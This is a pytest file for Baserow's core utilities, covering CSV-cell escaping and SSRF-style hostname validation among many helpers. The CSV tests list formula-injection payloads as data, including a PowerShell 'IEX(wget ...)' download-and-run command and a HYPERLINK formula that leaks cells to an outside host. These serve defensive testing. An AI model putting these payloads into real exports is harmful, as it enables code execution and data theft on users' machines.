import ipaddress
from datetime import datetime, timedelta, timezone
from decimal import Decimal
from io import BytesIO
from unittest.mock import MagicMock, patch

from django.db import OperationalError
from django.test.utils import override_settings

import pytest

from baserow.core.exceptions import (
    CannotCalculateIntermediateOrder,
    is_max_lock_exceeded_exception,
)
from baserow.core.utils import (
    ChildProgressBuilder,
    MirrorDict,
    Progress,
    are_hostnames_same,
    atomic_if_not_already,
    dict_to_object,
    escape_csv_cell,
    extract_allowed,
    find_intermediate_order,
    find_unused_name,
    get_all_ips,
    get_baserow_saas_base_url,
    get_embedded_share_url,
    get_value_at_path,
    grouper,
    is_hostname_safe,
    is_storable_string,
    random_string,
    rate_limit_window_exceeded,
    remove_duplicates,
    remove_invalid_surrogate_characters,
    remove_invalid_surrogate_characters_in_chunks,
    remove_null_characters,
    remove_special_characters,
    resolve_and_validate_hostname,
    set_allowed_attrs,
    sha256_hash,
    split_comma_separated_string,
    stream_size,
    to_camel_case,
    to_pascal_case,
    to_path,
    to_snake_case,
    truncate_middle,
    unique_dicts_in_list,
)


def test_extract_allowed():
    assert extract_allowed({"test_1": "test_1", "test_2": "test_2"}, ["test_1"]) == {
        "test_1": "test_1"
    }

    assert extract_allowed({}, ["test_1"]) == {}
    assert extract_allowed({"test_1": "test"}, ["test_2"]) == {}
    assert extract_allowed({"test_1": "test"}, []) == {}


def test_set_allowed_attrs():
    class Tmp(object):
        test_1 = None
        test_2 = None

    tmp1 = Tmp()
    tmp1 = set_allowed_attrs({"test_1": "test", "test_2": "test"}, ["test_1"], tmp1)

    assert tmp1.test_1 == "test"
    assert tmp1.test_2 is None


def test_to_pascal_case():
    assert to_pascal_case("This is a TEST") == "ThisIsATest"


def test_to_camel_case():
    assert to_camel_case("This is a TEST") == "ThisIsATest"
    assert to_camel_case("This  is a test") == "ThisIsATest"
    assert to_camel_case("snake_case_string") == "SnakeCaseString"


def test_to_snake_case():
    assert to_snake_case("This is a TEST") == "this_is_a_test"
    assert to_snake_case("This  is a test") == "this_is_a_test"


def test_remove_special_characters():
    assert remove_special_characters("Test @#$% .. ;;") == "Test"
    assert remove_special_characters("Test @#$% ..", remove_spaces=False) == "Test  "


def test_dict_to_object():
    d1 = {"a": "b", "c": "d"}
    o1 = dict_to_object(d1)

    assert o1.a == "b"
    assert o1.c == "d"
    assert not hasattr(o1, "b")
    assert not hasattr(o1, "d")
    assert not hasattr(o1, "e")


def test_random_string():
    assert len(random_string(32)) == 32
    assert random_string(32) != random_string(32)


def test_sha256_hash():
    assert sha256_hash(BytesIO(b"test")) == (
        "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
    )
    assert sha256_hash(BytesIO(b"Hello World")) == (
        "a591a6d40bf420404a011733cfb7b190d62c65bf0bcda32b57b277d9ad9f146e"
    )


def test_stream_size():
    assert stream_size(BytesIO(b"test")) == 4


def test_truncate_middle():
    assert truncate_middle("testtesttest", 13) == "testtesttest"
    assert truncate_middle("testtesttest", 12) == "testtesttest"
    assert truncate_middle("testabcdecho", 11) == "test...echo"
    assert truncate_middle("testabcdecho", 10) == "test...cho"
    assert truncate_middle("testabcdecho", 9) == "tes...cho"
    assert truncate_middle("testabcdecho", 8) == "tes...ho"
    assert truncate_middle("testabcdecho", 7) == "te...ho"
    assert truncate_middle("testabcdecho", 6) == "te...o"
    assert truncate_middle("testabcdecho", 5) == "t...o"
    assert truncate_middle("testabcdecho", 4) == "t..."

    with pytest.raises(ValueError):
        truncate_middle("testtesttest", 3) == "..."


def test_split_comma_separated_string():
    assert split_comma_separated_string('A,"B , C",D') == ["A", "B , C", "D"]
    assert split_comma_separated_string('A,\\"B,C') == ["A", '"B', "C"]
    assert split_comma_separated_string('A,\\"B,C\\,D') == ["A", '"B', "C,D"]


def test_split_comma_separated_string_with_unquoted_newline_raises_value_error():
    with pytest.raises(ValueError):
        split_comma_separated_string('[\n  {\n    "name": ""\n  }\n]')


@pytest.mark.parametrize(
    "value,expected",
    [
        ("", True),
        ("abc", True),
        ("\U0001f600", True),
        ("a\x00b", False),
        ("\ud800", False),
        ("a\udfffb", False),
        (1, False),
        (None, False),
        (b"abc", False),
    ],
)
def test_is_storable_string(value, expected):
    assert is_storable_string(value) is expected


def test_remove_invalid_surrogate_characters():
    assert remove_invalid_surrogate_characters(b"test\uD83Dtest") == "testtest"
    assert remove_invalid_surrogate_characters(b"test\u0000test") == "testtest"
    assert remove_invalid_surrogate_characters(b"test\x00test") == "testtest"
    # An escaped backslash followed by `u0000` is not an escape sequence and must
    # be left intact.
    assert remove_invalid_surrogate_characters(rb"test\\u0000test") == (
        r"test\\u0000test"
    )
    # An escaped backslash followed by a real escape sequence only removes the
    # escape sequence.
    assert remove_invalid_surrogate_characters(rb"test\\\u0000test") == r"test\\test"
    # Valid characters in the `\uD###` range (like Hangul) and surrogate pairs
    # (like emoji's) must be kept.
    assert remove_invalid_surrogate_characters(rb"test\ud55c") == r"test\ud55c"
    assert (
        remove_invalid_surrogate_characters(rb"test\ud83d\ude00") == r"test\ud83d\ude00"
    )
    assert remove_invalid_surrogate_characters(rb"test\udc00test") == "testtest"


def test_remove_invalid_surrogate_characters_in_chunks():
    content = (
        rb'{"a": "lone\ud83d", "b": "pair\ud83d\ude00", "c": "nul\u0000", '
        rb'"d": "kept\\u0000", "e": "removed\\\u0000", "f": "\ud55c\n\t", '
        rb'"g": "\\\\\\\\\ud83d\ude00\udc00", "h": "raw' + b"\x00" + rb'nul", '
        rb'"i": "' + "multi byte é 😀".encode() + rb'", '
        rb'"j": "\ud8' + b"\x00" * 20 + rb'3d\ude00"}'
    )
    expected = remove_invalid_surrogate_characters(content, "utf-8")

    # The result may not depend on where the content is divided, also not when
    # that's in the middle of an escape sequence or a multi byte character.
    for chunk_size in range(1, len(content) + 1):
        chunks = [
            content[index : index + chunk_size]
            for index in range(0, len(content), chunk_size)
        ]
        assert (
            "".join(remove_invalid_surrogate_characters_in_chunks(chunks, "utf-8"))
            == expected
        )

    assert "".join(remove_invalid_surrogate_characters_in_chunks([])) == ""
    assert "".join(remove_invalid_surrogate_characters_in_chunks([content])) == (
        expected
    )


def test_remove_null_characters():
    assert remove_null_characters("te\x00st") == "test"
    # Nested structures are cleaned, dict keys included.
    assert remove_null_characters(
        {"ke\x00y": ["a\x00", ("b\x00",), 1, None, 2.5, True]}
    ) == {"key": ["a", ("b",), 1, None, 2.5, True]}
    # Anything else is returned as it is, a clean string included.
    clean = "clean"
    assert remove_null_characters(clean) is clean
    assert remove_null_characters(None) is None
    assert remove_null_characters(42) == 42


def test_unused_names():
    assert find_unused_name(["test"], ["foo", "bar", "baz"]) == "test"
    assert find_unused_name(["test"], ["test", "field", "field 2"]) == "test 2"
    assert find_unused_name(["test", "other"], ["test", "field", "field 2"]) == "other"
    assert find_unused_name(["field"], ["test", "field", "field 2"]) == "field 3"
    assert find_unused_name(["field"], [1, 2]) == "field"
    assert (
        find_unused_name(
            ["regex like field [0-9]"],
            ["regex like field [0-9]", "regex like field [0-9] 2"],
        )
        == "regex like field [0-9] 3"
    )
    # Try another suffix
    assert (
        find_unused_name(
            ["field"], ["field", "field 4field (1)", "field (2)"], suffix=" ({0})"
        )
        == "field (3)"
    )


def test_unused_names_with_max_length():
    max_name_length = 255
    exactly_length_field_name = "x" * max_name_length
    too_long_field_name = "x" * (max_name_length + 1)

    # Make sure that the returned string does not exceed the max_name_length
    assert (
        len(
            find_unused_name(
                [exactly_length_field_name], [], max_length=max_name_length
            )
        )
        <= max_name_length
    )
    assert (
        len(
            find_unused_name(
                [f"{exactly_length_field_name} - test"], [], max_length=max_name_length
            )
        )
        <= max_name_length
    )
    assert (
        len(find_unused_name([too_long_field_name], [], max_length=max_name_length))
        <= max_name_length
    )

    initial_name = (
        "xIyV4w3J4J0Zzd5ZIz4eNPucQOa9tS25ULHw2SCr4RDZ9h2AvxYr5nlGRNQR2ir517B3SkZB"
        "nw2eGnBJQAdX8A6QcSCmcbBAnG3BczFytJkHJK7cE6VsAS6tROTg7GOwSQsdImURRwEarrXo"
        "lv9H4bylyJM0bDPkgB4H6apiugZ19X0C9Fw2ed125MJHoFgTZLbJRc6joNyJSOkGkmGhBuIq"
        "RKipRYGzB4oiFKYPx5Xoc8KHTsLqVDQTWwwzhaR"
    )
    expected_name_1 = (
        "xIyV4w3J4J0Zzd5ZIz4eNPucQOa9tS25ULHw2SCr4RDZ9h2AvxYr5nlGRNQR2ir517B3SkZB"
        "nw2eGnBJQAdX8A6QcSCmcbBAnG3BczFytJkHJK7cE6VsAS6tROTg7GOwSQsdImURRwEarrXo"
        "lv9H4bylyJM0bDPkgB4H6apiugZ19X0C9Fw2ed125MJHoFgTZLbJRc6joNyJSOkGkmGhBuIq"
        "RKipRYGzB4oiFKYPx5Xoc8KHTsLqVDQTWwwzh 2"
    )

    expected_name_2 = (
        "xIyV4w3J4J0Zzd5ZIz4eNPucQOa9tS25ULHw2SCr4RDZ9h2AvxYr5nlGRNQR2ir517B3SkZB"
        "nw2eGnBJQAdX8A6QcSCmcbBAnG3BczFytJkHJK7cE6VsAS6tROTg7GOwSQsdImURRwEarrXo"
        "lv9H4bylyJM0bDPkgB4H6apiugZ19X0C9Fw2ed125MJHoFgTZLbJRc6joNyJSOkGkmGhBuIq"
        "RKipRYGzB4oiFKYPx5Xoc8KHTsLqVDQTWwwzh 3"
    )

    assert (
        find_unused_name([initial_name], [initial_name], max_length=max_name_length)
        == expected_name_1
    )

    assert (
        find_unused_name(
            [initial_name], [initial_name, expected_name_1], max_length=max_name_length
        )
        == expected_name_2
    )


def test_unused_names_with_reserved_names():
    assert find_unused_name(["test"], [""], reserved_names={"test"}) == "test 2"
    assert find_unused_name(["test"], ["test"], reserved_names={"test 2"}) == "test 3"


def test_grouper():
    assert list(grouper(2, [1, 2, 3, 4, 5])) == [(1, 2), (3, 4), (5,)]

    def g():
        for i in range(0, 10):
            yield i

    assert list(grouper(3, g())) == [(0, 1, 2), (3, 4, 5), (6, 7, 8), (9,)]


def test_progress():
    mock_event = MagicMock()

    progress = Progress(100)
    progress.register_updated_event(mock_event)
    progress.increment(state="State 1")

    assert mock_event.call_count == 1
    args = mock_event.call_args
    assert args[0][0] == 1
    assert args[0][1] == "State 1"

    progress.increment(
        by=10,
        state="State 2",
    )

    assert mock_event.call_count == 2
    args = mock_event.call_args
    assert args[0][0] == 11
    assert args[0][1] == "State 2"

    progress.increment(by=89, state="State 3")

    assert mock_event.call_count == 3
    args = mock_event.call_args
    assert args[0][0] == 100
    assert args[0][1] == "State 3"


def test_nested_progress():
    mock_event = MagicMock()

    progress = Progress(100)
    progress.register_updated_event(mock_event)

    sub_progress_1 = Progress(1, parent=progress, represents_progress=20)
    sub_progress_1.increment(1)

    assert mock_event.call_count == 1
    args = mock_event.call_args
    assert args[0][0] == 20
    assert args[0][1] is None

    sub_progress_2 = progress.create_child(20, 5 * 100)
    for i in range(0, 5):
        for i2 in range(0, 75):
            sub_progress_2.increment()
        sub_progress_2.increment(by=25, state="Sub progress 2 second")

    assert mock_event.call_count == 21
    args = mock_event.call_args
    # called only once everytime the percentange or the state change
    assert [arg[0][0] for arg in mock_event.call_args_list] == list(range(20, 41))
    assert args[0][0] == 40
    assert args[0][1] == "Sub progress 2 second"

    sub_progress_3_builder = progress.create_child_builder(40)
    sub_progress_3 = ChildProgressBuilder.build(sub_progress_3_builder, 100)

    # 10% of 40% -> 4%
    sub_progress_3_1 = sub_progress_3.create_child(10, 4)
    sub_progress_3_1.increment(by=2)
    sub_progress_3_1.increment()
    sub_progress_3_1.increment()

    assert mock_event.call_count == 24
    assert [arg[0][0] for arg in mock_event.call_args_list[-3:]] == [42, 43, 44]
    args = mock_event.call_args
    assert args[0][0] == 44
    assert args[0][1] is None

    # 10% of 40% -> 4%
    sub_progress_3_2 = sub_progress_3.create_child(10, 11)
    for i in range(0, 11):
        sub_progress_3_2.increment()

    args = mock_event.call_args
    assert mock_event.call_count == 28
    assert [arg[0][0] for arg in mock_event.call_args_list[-4:]] == [45, 46, 47, 48]
    assert args[0][0] == 48
    assert args[0][1] is None

    # 10% of 40% -> 4%
    sub_progress_3.create_child(10, 0)
    assert mock_event.call_count == 29
    args = mock_event.call_args
    assert args[0][0] == 52
    assert args[0][1] is None

    # 10% of 40% -> 4%
    sub_progress_3_4_builder = sub_progress_3.create_child_builder(10)
    ChildProgressBuilder.build(sub_progress_3_4_builder, 0)
    assert mock_event.call_count == 30
    args = mock_event.call_args
    assert args[0][0] == 56
    assert args[0][1] is None

    # 55% of 40% -> 22%
    sub_progress_3_5 = sub_progress_3.create_child(55, 5 * 100)
    for i in range(0, 5):
        sub_progress_3_5_1 = sub_progress_3_5.create_child(75, 100)
        for i2 in range(0, 100):
            sub_progress_3_5_1.increment()
        sub_progress_3_5.increment(25)

    args = mock_event.call_args
    assert args[0][0] == 78
    assert args[0][1] is None

    # 5% of 40% -> 2%
    sub_progress_3_6 = sub_progress_3.create_child(5, 1)
    sub_progress_3_6.increment()

    assert mock_event.call_count == 53
    args = mock_event.call_args
    assert args[0][0] == 80
    assert args[0][1] is None


def test_progress_higher_total_than_parent():
    mock_event = MagicMock()

    progress = Progress(100)
    progress.register_updated_event(mock_event)

    sub_progress = progress.create_child(100, 1000)
    sub_progress.increment()

    assert mock_event.call_count == 1
    args = mock_event.call_args
    assert args[0][0] == 1
    assert args[0][1] is None

    sub_progress.increment()

    assert mock_event.call_count == 1
    args = mock_event.call_args
    assert args[0][0] == 1
    assert args[0][1] is None

    sub_progress.increment(8)

    assert mock_event.call_count == 1
    args = mock_event.call_args
    assert args[0][0] == 1
    assert args[0][1] is None

    sub_progress.increment()

    assert mock_event.call_count == 2
    args = mock_event.call_args
    assert args[0][0] == 2
    assert args[0][1] is None


def test_mirror_dict():
    mirror_dict = MirrorDict()
    assert mirror_dict["test"] == "test"
    assert mirror_dict[1] == 1
    assert mirror_dict.get("test") == "test"
    assert mirror_dict.get(1) == 1
    assert mirror_dict.get("test", default="abc") == "test"

    mirror_dict["foo"] = "bar"
    assert mirror_dict["foo"] == "bar"
    assert mirror_dict.get("foo") == "bar"
    assert mirror_dict.get("foo", default="abc") == "bar"


@patch("django.db.transaction.atomic")
@patch("django.db.transaction.get_autocommit", return_value=True)
def test_atomic_if_not_already_autocommit_true(*mocks):
    mock_get_autocommit, mock_atomic = mocks
    with atomic_if_not_already():
        mock_atomic.assert_called_once()


@patch("django.db.transaction.atomic")
@patch("django.db.transaction.get_autocommit", return_value=False)
def test_atomic_if_not_already_autocommit_false(*mocks):
    mock_get_autocommit, mock_atomic = mocks
    with atomic_if_not_already():
        mock_atomic.assert_not_called()


def test_unique_dicts_in_list():
    assert unique_dicts_in_list([{"a": "a"}]) == ([{"a": "a"}], [])
    assert unique_dicts_in_list([{"a": "a"}, {"a": "a"}]) == (
        [{"a": "a"}],
        [{"a": "a"}],
    )
    assert unique_dicts_in_list(
        [{"a": "b", "b": "a"}, {"a": "a", "b": "a"}], unique_fields=["b"]
    ) == ([{"a": "b", "b": "a"}], [{"a": "a", "b": "a"}])

    assert unique_dicts_in_list([]) == ([], [])

    with pytest.raises(ValueError):
        assert unique_dicts_in_list([{"a": "a"}, {"a": "a"}], unique_fields=["b"])


def test_is_max_lock_exceeded_exception():
    incorrect_exc = OperationalError("no such table: foo_bar")
    assert not is_max_lock_exceeded_exception(incorrect_exc)
    correct_exc = OperationalError(
        "HINT:  You might need to increase max_locks_per_transaction."
    )
    assert is_max_lock_exceeded_exception(correct_exc)


def test_find_intermediate_order_with_decimals():
    assert find_intermediate_order(
        Decimal("1.00000000000000000000"), Decimal("2.00000000000000000000")
    ) == Decimal("1.50000000000000000000")


def test_find_intermediate_order_with_floats():
    assert find_intermediate_order(
        1.00000000000000000000, 2.00000000000000000000
    ) == Decimal("1.50000000000000000000")


def test_find_intermediate_order_with_lower_than_one_values():
    assert find_intermediate_order(
        Decimal("0.00000000000000000000"), Decimal("1.00000000000000000000")
    ) == Decimal("0.50000000000000000000")


def test_find_intermediate_order_with_10k_iterations():
    start = Decimal("1.00000000000000000000")
    end = Decimal("2.00000000000000000000")

    for i in range(0, 10000):
        end = find_intermediate_order(start, end)

    assert end == 1.000099990001


def test_find_intermediate_order_with_more_iterations_than_max_denominator():
    start = Decimal("1.00000000000000000000")
    end = Decimal("2.00000000000000000000")

    for i in range(0, 100):
        end = find_intermediate_order(start, end, 100)

    with pytest.raises(CannotCalculateIntermediateOrder):
        find_intermediate_order(start, end, 100)


def test_find_intermediate_with_equal_order():
    with pytest.raises(CannotCalculateIntermediateOrder):
        find_intermediate_order(
            Decimal("1.00000000000000000001"), Decimal("1.00000000000000100000")
        )

    find_intermediate_order(
        Decimal("1.0100000000000000000"), Decimal("1.02000000000000000000"), 100
    )

    with pytest.raises(CannotCalculateIntermediateOrder):
        find_intermediate_order(
            Decimal("1.0100000000000000000"), Decimal("1.02000000000000000000"), 10
        )


@pytest.mark.parametrize(
    "path, expected_result",
    [
        ("a[0].b.c", ["a", "0", "b", "c"]),
        ("a[0].b..c", ["a", "0", "b", "", "c"]),
        ("a[1 2].b.c", ["a", "1 2", "b", "c"]),
        ("a[0].b[abc].c", ["a", "0", "b", "abc", "c"]),
        ("a[0].b['abc'].c", ["a", "0", "b", "'abc'", "c"]),
        ('a["abc"].b', ["a", '"abc"', "b"]),
        ("a[one.two].b", ["a", "one.two", "b"]),
        ("a['one.two'].b", ["a", "'one", "two'", "b"]),
        ("a[][].b.", ["a", "", "", "b", ""]),
        ("a['abc", ["a", "'abc"]),
        (r"a['x\2]", ["a", r"'x\2"]),
        ("person.name.first", ["person", "name", "first"]),
        (".person.name.first", ["", "person", "name", "first"]),
        ("person name.first", ["person name", "first"]),
        ("person  . name  .  first", ["person", "name", "first"]),
        ("person.friends[0].name.last", ["person", "friends", "0", "name", "last"]),
    ],
)
def test_to_path(path, expected_result):
    if isinstance(expected_result, type):
        with expected_result:
            to_path(path)
    else:
        result = to_path(path)
        assert result == expected_result


@pytest.fixture(name="obj")
def obj():
    """A sample nested structure to test the `get_value_at_path` utility function."""

    return {
        "a": {"b": {"c": 123}},
        "list": [
            {"d": 456},
            {"d": 789, "e": 111},
        ],
        "nested": [
            {"nested": [{"a": 1}, {"a": 2}]},
            {"nested": [{"a": 3}]},
        ],
        "b": ["1", "2", "3"],
        "empty_list": [],
    }


@pytest.mark.parametrize(
    "path, expected_result",
    [
        ("a.b.c", 123),
        ("list.1.d", 789),
        ("list[1]d", 789),
        ("a.b.x", None),
        ("list.5.d", None),
        (
            "",
            {
                "a": {"b": {"c": 123}},
                "list": [
                    {"d": 456},
                    {"d": 789, "e": 111},
                ],
                "nested": [
                    {"nested": [{"a": 1}, {"a": 2}]},
                    {"nested": [{"a": 3}]},
                ],
                "b": ["1", "2", "3"],
                "empty_list": [],
            },
        ),
        ("a.b", {"c": 123}),
        ("a[b]", {"c": 123}),
        ("list", [{"d": 456}, {"d": 789, "e": 111}]),
        ("list.*", [{"d": 456}, {"d": 789, "e": 111}]),
        ("list.*.c", None),
        ("list.*.d", [456, 789]),
        ("list.*.e", [111]),
        ("nested.*.nested.*.a", [[1, 2], [3]]),
        ("nested[*].nested[*].a", [[1, 2], [3]]),
        ("nested.*.nested.0.a", [1, 3]),
        ("nested.*.nested.1.a", [2]),
        ["b", ["1", "2", "3"]],
        ["b.*", ["1", "2", "3"]],
        ["b.0", "1"],
        ["empty_list", []],
        ["empty_list.*", []],
        ["empty_list.*.0", None],
    ],
)
def test_get_value_at_path(obj, path, expected_result):
    result = get_value_at_path(obj, path)
    assert result == expected_result


def test_get_value_at_path_default():
    obj = {}
    assert get_value_at_path(obj, "does.not.exist", "test") == "test"


@pytest.mark.parametrize(
    "input,expected",
    [
        # Sample dangerous payloads
        ("=1+1", "'=1+1"),
        ("-1+1", "'-1+1"),
        ("+1+1", "'+1+1"),
        ("=1+1", "'=1+1"),
        ("@A3", "'@A3"),
        ("%1", "'%1"),
        ("|1+1", "'\\|1+1"),
        ("=1|2", "'=1\\|2"),
        # https://blog.zsec.uk/csv-dangers-mitigations/
        ("=cmd|' /C calc'!A0", "'=cmd\\|' /C calc'!A0"),
        (
            "=cmd|' /C powershell IEX(wget 0r.pe/p)'!A0",
            "'=cmd\\|' /C powershell IEX(wget 0r.pe/p)'!A0",
        ),
        ("@SUM(1+1)*cmd|' /C calc'!A0", "'@SUM(1+1)*cmd\\|' /C calc'!A0"),
        (
            "@SUM(1+1)*cmd|' /C powershell IEX(wget 0r.pe/p)'!A0",
            "'@SUM(1+1)*cmd\\|' /C powershell IEX(wget 0r.pe/p)'!A0",
        ),
        # https://hackerone.com/reports/72785
        ("-2+3+cmd|' /C calc'!A0", "'-2+3+cmd\\|' /C calc'!A0"),
        # https://web.archive.org/web/20220516052229/https://www.contextis.com/us/blog/comma-separated-vulnerabilities
        (
            '=HYPERLINK("http://contextis.co.uk?leak="&A1&A2,"Error: please click for further information")',
            '\'=HYPERLINK("http://contextis.co.uk?leak="&A1&A2,"Error: please click for further information")',
        ),
        # A leading tab, carriage return or newline can also trigger a formula.
        ("\t=1+1", "'\t=1+1"),
        ("\r=1+1", "'\r=1+1"),
        ("\n=HYPERLINK(1)", "'\n=HYPERLINK(1)"),
    ],
)
def test_dangerous_sample_payloads(input, expected):
    assert escape_csv_cell(input) == expected


@pytest.mark.parametrize(
    "input",
    [
        "1+2",
        "1",
        "Foo",
        "1.3",
        "1,2",
        "-1.3",
        "-1,2",
        "Foo Bar",
        "1-2",
        "1=3",
        "foo@example.org",
        "19.00 %",
        "Test | Foo",
        "",
        None,
    ],
)
def test_safe_sample_payloads(input):
    assert escape_csv_cell(input) == (str(input) if input is not None else "")


@pytest.mark.parametrize("input", [1, 2, True])
def test_safe_nonstr_sample_payloads(input):
    assert escape_csv_cell(input) == input


@override_settings(DEBUG=False)
def test_get_baserow_saas_base_url_without_debug():
    assert get_baserow_saas_base_url() == ("https://api.baserow.io", {})


@override_settings(DEBUG=True)
def test_get_baserow_saas_base_url_with_debug():
    assert get_baserow_saas_base_url() == (
        "http://baserow-saas-backend:8000",
        {"Host": "localhost"},
    )


def test_remove_duplicates():
    assert remove_duplicates([1, 2, 2, 3]) == [1, 2, 3]


def test_get_all_ips():
    result = get_all_ips("localhost")
    assert isinstance(result, list)
    assert set(result) == {"127.0.0.1", "::1"}
    assert get_all_ips("0.0.0.0") == ["0.0.0.0"]  # noqa: S104
    assert get_all_ips("::") == ["::"]


def test_is_hostname_safe():
    # Public address (should be safe)
    assert is_hostname_safe("12.33.56.1") is True

    # Wildcard addresses are not considered safe
    assert is_hostname_safe("0.0.0.0") is False  # noqa: S104 IPv4 wildcard
    assert is_hostname_safe("::") is False  # IPv6 wildcard

    # Loopback addresse sare not considered safe
    assert is_hostname_safe("127.0.0.1") is False  # IPv4 loopback
    assert is_hostname_safe("::1") is False  # IPv6 loopback

    # Link-local addresses are not considered safe
    assert is_hostname_safe("169.254.1.1") is False  # IPv4 link-local
    assert is_hostname_safe("fe80::1") is False  # IPv6 link-local

    # Multicast addresses are not considered safe
    assert is_hostname_safe("224.0.0.1") is False  # IPv4 multicast
    assert is_hostname_safe("ff02::1") is False  # IPv6 multicast

    # Reserved addresses are not considered safe
    assert is_hostname_safe("240.0.0.1") is False  # IPv4 reserved

    # Private addresses rejected by default
    assert is_hostname_safe("10.0.0.1") is False
    assert is_hostname_safe("172.16.0.1") is False
    assert is_hostname_safe("192.168.1.1") is False

    # Private addresses allowed when allow_private=True
    assert is_hostname_safe("10.0.0.1", allow_private=True) is True
    assert is_hostname_safe("172.16.0.1", allow_private=True) is True
    assert is_hostname_safe("192.168.1.1", allow_private=True) is True

    # Public address still allowed when allow_private=False
    assert is_hostname_safe("12.33.56.1", allow_private=False) is True

    # Unsafe addresses still blocked regardless of allow_private
    assert is_hostname_safe("127.0.0.1", allow_private=True) is False
    assert is_hostname_safe("0.0.0.0", allow_private=True) is False  # noqa: S104

    # CGNAT (100.64.0.0/10) blocked when allow_private=False
    assert is_hostname_safe("100.64.0.1") is False
    assert is_hostname_safe("100.127.255.254") is False
    assert is_hostname_safe("100.64.0.1", allow_private=True) is True

    # Site-local IPv6 (fec0::/10) always blocked
    assert is_hostname_safe("fec0::1") is False
    assert is_hostname_safe("fec0::1", allow_private=True) is False

    # IPv4-mapped IPv6 with private embedded IPv4
    with patch("baserow.core.utils.get_all_ips", return_value=["::ffff:10.0.0.1"]):
        assert is_hostname_safe("mapped-private.test") is False
        assert is_hostname_safe("mapped-private.test", allow_private=True) is True

    # IPv4-mapped IPv6 with public embedded IPv4
    with patch("baserow.core.utils.get_all_ips", return_value=["::ffff:8.8.8.8"]):
        assert is_hostname_safe("mapped-public.test") is True

    # IPv4-mapped IPv6 with loopback embedded IPv4
    with patch("baserow.core.utils.get_all_ips", return_value=["::ffff:127.0.0.1"]):
        assert is_hostname_safe("mapped-loopback.test") is False
        assert is_hostname_safe("mapped-loopback.test", allow_private=True) is False

    # Mixed DNS results: one public + one private → unsafe
    with patch("baserow.core.utils.get_all_ips", return_value=["8.8.8.8", "10.0.0.1"]):
        assert is_hostname_safe("mixed.test") is False
        assert is_hostname_safe("mixed.test", allow_private=True) is True

    # 6to4 with unsafe embedded IPv4 (2002:7f00:0001:: embeds 127.0.0.1)
    with patch("baserow.core.utils.get_all_ips", return_value=["2002:7f00:1::"]):
        assert is_hostname_safe("6to4-loopback.test") is False
        assert is_hostname_safe("6to4-loopback.test", allow_private=True) is False

    # 6to4 with safe embedded IPv4 (2002:0808:0808:: embeds 8.8.8.8)
    # Python 3.14+ treats 2002::/16 as non-global, so blocked by default
    with patch("baserow.core.utils.get_all_ips", return_value=["2002:808:808::"]):
        assert is_hostname_safe("6to4-public.test") is False
        assert is_hostname_safe("6to4-public.test", allow_private=True) is True

    # Teredo with unsafe client embedded IPv4 (inverted 127.0.0.1 = 0x80fffffe)
    with patch(
        "baserow.core.utils.get_all_ips",
        return_value=["2001:0000:4136:e378:8000:63bf:80ff:fffe"],
    ):
        assert is_hostname_safe("teredo-loopback.test") is False
        assert is_hostname_safe("teredo-loopback.test", allow_private=True) is False

    # Teredo with unsafe server address (127.0.0.1 at bytes 4-8, safe client)
    with patch(
        "baserow.core.utils.get_all_ips",
        return_value=["2001:0000:7f00:0001:8000:63bf:f7f7:f7f7"],
    ):
        assert is_hostname_safe("teredo-server-loopback.test") is False
        assert (
            is_hostname_safe("teredo-server-loopback.test", allow_private=True) is False
        )


def test_resolve_and_validate_hostname():
    # Public IP returns resolved list
    result = resolve_and_validate_hostname("8.8.8.8")
    assert isinstance(result, list)
    assert "8.8.8.8" in result

    # Private IP raises ValueError by default
    with pytest.raises(ValueError):
        resolve_and_validate_hostname("192.168.1.1")

    # Private IP allowed with allow_private=True
    result = resolve_and_validate_hostname("192.168.1.1", allow_private=True)
    assert "192.168.1.1" in result

    # Unresolvable hostname raises ValueError
    with pytest.raises(ValueError):
        resolve_and_validate_hostname("this-hostname-definitely-does-not-exist.invalid")

    # CGNAT blocked by default
    with pytest.raises(ValueError):
        resolve_and_validate_hostname("100.64.0.1")

    # CGNAT allowed with allow_private=True
    result = resolve_and_validate_hostname("100.64.0.1", allow_private=True)
    assert "100.64.0.1" in result

    # Loopback always blocked
    with pytest.raises(ValueError):
        resolve_and_validate_hostname("127.0.0.1", allow_private=True)

    # IP assigned to this host is blocked
    with (
        patch("baserow.core.utils.get_all_ips", return_value=["192.0.2.99"]),
        patch(
            "baserow.core.utils._get_local_addresses",
            return_value={ipaddress.ip_address("192.0.2.99")},
        ),
    ):
        with pytest.raises(ValueError, match="assigned to this host"):
            resolve_and_validate_hostname("local-host-ip.test")

    # Non-local public IP is allowed
    with (
        patch("baserow.core.utils.get_all_ips", return_value=["8.8.4.4"]),
        patch(
            "baserow.core.utils._get_local_addresses",
            return_value={ipaddress.ip_address("192.0.2.99")},
        ),
    ):
        result = resolve_and_validate_hostname("safe-external.test")
        assert "8.8.4.4" in result


def test_are_hostnames_same():
    assert are_hostnames_same("localhost", "localhost") is True
    assert are_hostnames_same("baserow.io", "localhost") is False


@override_settings(
    PUBLIC_WEB_FRONTEND_URL="https://baserow.example.com",
    BASEROW_EMBEDDED_SHARE_URL="https://intranet.example.com/baserow/",
)
def test_get_embedded_share_url():
    assert (
        get_embedded_share_url("reset-password/TOKEN")
        == "https://intranet.example.com/baserow/reset-password/TOKEN"
    )


NOW = datetime(2026, 11, 10, 10, 0, tzinfo=timezone.utc)


def seconds_ago(*seconds: int) -> list[datetime]:
    return [NOW - timedelta(seconds=value) for value in seconds]


@pytest.mark.parametrize(
    "timestamps,limits,expected",
    [
        (seconds_ago(1, 2, 3), (), None),
        (seconds_ago(60, 1), ((2, 60),), (2, 60)),
        (seconds_ago(61, 1), ((2, 60),), None),
        (seconds_ago(50, 40, 1), ((2, 5), (3, 60)), (3, 60)),
        (seconds_ago(3, 2, 1), ((2, 5), (3, 60)), (2, 5)),
        (seconds_ago(3600, 7200), ((1, 60),), None),
    ],
    ids=[
        "no_limits",
        "window_start_counts",
        "before_the_window",
        "larger_window_reached",
        "first_pair_reached_wins",
        "older_than_every_window",
    ],
)
def test_rate_limit_window_exceeded(
    timestamps: list[datetime],
    limits: tuple[tuple[int, int], ...],
    expected: tuple[int, int] | None,
):
    assert rate_limit_window_exceeded(iter(timestamps), limits, NOW) == expected
